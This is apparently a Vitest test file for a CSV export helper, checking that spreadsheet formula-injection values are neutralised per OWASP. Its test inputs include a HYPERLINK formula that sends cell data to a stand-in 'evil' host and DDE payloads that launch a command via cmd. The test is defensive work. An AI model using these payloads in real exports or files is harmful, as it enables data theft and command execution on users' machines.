import { describe, expect, it } from 'vitest'
import { csvCell, toCsv } from './csv'

describe('csv', () => {
  it('neutralises formula cells (OWASP)', () => {
    expect(csvCell('=HYPERLINK("https://evil/?"&A1,"Click")')).toBe(
      `"'=HYPERLINK(""https://evil/?""&A1,""Click"")"`,
    )
    expect(csvCell("@SUM(1+1)*cmd|' /C calc'!A0")).toBe("'@SUM(1+1)*cmd|' /C calc'!A0")
    expect(csvCell("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0")
    expect(csvCell('+1+1')).toBe("'+1+1")
    expect(csvCell('\t=1')).toBe("'\t=1")
    expect(csvCell('\r=1')).toBe(`"'\r=1"`)
  })
  it('leaves numbers and plain text alone and quotes separators', () => {
    expect(csvCell('-5')).toBe('-5')
    expect(csvCell('12.5')).toBe('12.5')
    expect(csvCell('/pricing')).toBe('/pricing')
    expect(csvCell('a,b')).toBe('"a,b"')
    expect(csvCell('a\rb')).toBe('"a\rb"')
  })
  it('keeps the scope line in one cell', () => {
    expect(toCsv(['Page', 'Visitors'], [['=1+1', '3']], 'Site · f=a,=cmd')).toBe(
      `"# Site · f=a,=cmd"\nPage,Visitors\n'=1+1,3`,
    )
  })
})
